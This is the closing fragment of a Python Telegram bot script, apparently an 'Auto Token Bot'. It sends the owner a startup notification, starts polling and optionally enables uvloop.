    log.info(f"🔁 Restored {len(_stream_tasks)} streams")

    try:
        await bot.send_message(
            OWNER_ID,
            f"{e(E_FIRE, '🔥')} <b>AUTO TOKEN BOT v3.6 ONLINE</b>\n"
            f"@{me.username}\n"
            f"{e(E_BOLT, '⚡')} SSE · Bank Only · Scam Filter\n"
            f"{e(E_ROCKET, '🚀')} Powered by {OWNER_USERNAME}",
            parse_mode="HTML",
        )
    except Exception as ex:
        log.warning(f"owner notify err: {ex}")

    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        import uvloop
        uvloop.install()
        log.info("🚀 UVLOOP ENABLED")
    except Exception:
        pass
    asyncio.run(main())
